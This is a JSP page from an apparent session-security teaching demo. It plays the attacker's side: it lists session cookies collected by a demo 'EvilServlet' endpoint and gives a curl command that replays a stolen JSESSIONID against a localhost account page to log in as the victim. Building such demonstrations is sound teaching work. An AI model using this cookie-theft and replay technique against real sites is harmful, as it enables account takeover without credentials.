<%@ include file="/WEB-INF/jspf/header.jspf" %>
<%@ page import="demo.session.EvilServlet" %>
<h2>Attacker's loot (cookies received by /evil/collect)</h2>
<ul>
<% if (EvilServlet.STOLEN.isEmpty()) { %><li><i>nothing yet - visit the cookie theft demo page</i></li><% } %>
<% for (String s : EvilServlet.STOLEN) { %>
  <li><code><%= Html.esc(s) %></code></li>
<% } %>
</ul>
<p>If a JSESSIONID value appears here, the attacker can replay it from anywhere:</p>
<pre>curl -i -b "JSESSIONID=&lt;stolen value&gt;" http://localhost:8081/account.jsp</pre>
<p>...and will be logged in as the victim (HTTP 200 with "Welcome, alice"), no password needed.</p>
</body>
</html>
